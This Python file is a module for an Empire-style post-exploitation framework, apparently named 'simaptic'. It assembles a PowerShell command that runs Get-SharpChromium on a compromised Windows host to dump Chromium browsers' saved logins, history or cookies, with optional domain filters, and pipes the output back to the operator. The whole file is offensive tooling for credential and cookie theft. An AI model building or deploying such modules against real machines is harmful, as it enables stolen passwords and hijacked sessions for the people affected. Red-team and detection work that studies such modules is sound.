import logging

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult

log = logging.getLogger(__name__)


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        module = context.module
        params = dict(context.params)
        script_end = " Get-SharpChromium"

        # check type
        if params["Type"].lower() not in ["all", "logins", "history", "cookies"]:
            log.error("Invalid value of Type, use default value: all")
            params["Type"] = "all"
        script_end += " -Type " + params["Type"]
        # check domain
        if params["Domains"].lower() != "":
            if params["Type"].lower() != "cookies":
                log.error("Domains can only be used with Type cookies")
            else:
                script_end += " -Domains ("
                for domain in params["Domains"].split(","):
                    script_end += "'" + domain + "',"
                script_end = script_end[:-1]
                script_end += ")"

        outputf = params.get("OutputFunction", "Out-String")
        script_end += (
            f" | {outputf} | "
            + '%{$_ + "`n"};"`n'
            + str(module.name.split("/")[-1])
            + ' completed!"'
        )

        return context.finish(script_end)
